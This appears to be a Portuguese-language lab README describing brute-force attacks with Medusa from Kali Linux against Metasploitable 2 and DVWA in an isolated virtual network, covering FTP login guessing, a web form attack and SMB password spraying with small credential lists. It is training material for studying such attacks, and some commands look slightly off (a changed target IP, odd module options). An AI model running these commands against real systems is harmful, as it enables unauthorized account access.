# Laboratório de Ataques de Força Bruta — Kali Linux + Medusa

Simulação de ataques de força bruta em FTP, formulário web (DVWA) e SMB (password spraying), usando Kali Linux + Medusa contra Metasploitable 2, em ambiente de rede isolada.

## Ambiente

- Kali Linux (atacante) e Metasploitable 2 (alvo) em VirtualBox, rede interna (host-only).
- DVWA rodando dentro do Metasploitable 2.

## Cenário 1 — Força bruta em FTP

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M ftp -t 6
```
## Cenário 2 — Formulário web (DVWA)

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M http\
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```
## Cenário 3 — Password spraying em SMB

Enumeração de usuários:
```bash
enum4linux -a 192.168.56.103 | tee enum4_output.txt
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Spraying:
```bash
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
```
## Arquivos importantes
[users.txt](https://github.com/user-attachments/files/36063396/users.txt)

[passwords.txt](https://github.com/user-attachments/files/36063408/passwords.txt)

